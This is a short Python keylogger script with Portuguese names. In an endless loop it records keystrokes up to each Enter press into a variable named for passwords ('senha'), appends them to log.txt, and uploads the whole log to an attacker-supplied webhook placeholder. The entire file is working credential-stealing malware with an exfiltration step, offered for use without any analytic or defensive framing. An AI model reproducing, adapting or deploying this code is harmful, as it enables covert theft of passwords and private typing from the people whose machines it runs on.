import keyboard as key
import requests as req
import time

path = 'log.txt'
webhook = 'Link-da-sua-webhook'

while True:
    with open(path, 'a') as arquivo:
        eventos = key.record('enter')
        senha = list(key.get_typed_strings(eventos))

        arquivo.write('\n')
        arquivo.write(senha[0])

    with open(path, 'r') as enviar:
        req.post(webhook, json = {
            'content': 'teste'
        }, files = {
            'file': enviar

        })
